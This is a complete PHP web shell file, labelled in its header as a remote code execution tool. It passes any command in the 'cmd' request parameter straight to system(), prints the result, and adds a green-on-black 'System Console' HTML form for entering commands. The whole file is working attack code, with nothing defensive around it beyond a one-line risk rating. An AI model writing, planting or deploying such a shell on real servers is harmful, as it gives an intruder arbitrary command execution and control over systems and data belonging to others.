<?php
/**
 * Simple PHP Web Shell
 * Usage: shell.php?cmd=whoami
 * Risk: CRITICAL - Remote Code Execution
 */

if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}
?>

<!DOCTYPE html>
<html>
<head>
    <title>System Console</title>
    <style>
        body { font-family: monospace; background: #1e1e1e; color: #00ff00; padding: 20px; }
        input[type="text"] { width: 70%; padding: 10px; background: #2d2d2d; color: #00ff00; border: 1px solid #00ff00; }
        input[type="submit"] { padding: 10px 20px; background: #00ff00; color: #000; border: none; cursor: pointer; }
        pre { background: #2d2d2d; padding: 15px; border: 1px solid #00ff00; margin-top: 10px; }
    </style>
</head>
<body>
    <h2>System Console</h2>
    <form method="GET">
        <input type="text" name="cmd" placeholder="Enter command..." autofocus>
        <input type="submit" value="Execute">
    </form>
</body>
</html>
